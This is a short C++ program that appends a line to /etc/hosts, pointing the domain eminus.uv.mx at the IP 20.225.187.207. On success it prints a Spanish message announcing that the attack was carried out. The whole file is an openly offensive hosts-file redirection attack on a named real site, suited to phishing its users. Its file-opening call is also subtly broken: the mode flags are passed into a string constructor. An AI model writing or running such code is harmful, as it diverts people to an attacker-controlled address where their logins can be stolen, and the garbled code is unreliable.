#include <iostream>
#include <fstream>
using namespace std;

int main()
{

    

    ofstream myfile(string("/etc/hosts", ios::out | ios::app));
    if (myfile.is_open())
    {
        
        myfile << "\n20.225.187.207 eminus.uv.mx";
        myfile.close();
        cout << "<ataque realizado>\n";
    }
    else
    {
        cout << "el programa requiere sudo\n";
    }

    cout << "presiona algo para salir";
    cin.get();
    return 0;

}


